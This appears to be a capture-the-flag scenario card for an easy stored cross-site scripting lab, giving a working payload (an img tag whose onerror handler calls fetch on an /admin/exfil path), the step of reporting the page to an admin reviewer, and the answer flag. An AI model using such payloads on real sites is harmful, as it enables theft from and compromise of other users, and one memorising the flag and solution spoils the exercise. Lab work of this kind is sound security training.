# Scenario 019 — Stored XSS in comment field

**Port:** 8019 · **Difficulty:** easy · **Mode:** black-box · **Vuln:** XSS-S

Post a comment with `<img src=x onerror=fetch('/admin/exfil')>` then submit `/` to /report.

## Flag
`FLAG{4165a3c2010f23636e84b5adcbc8011b}`
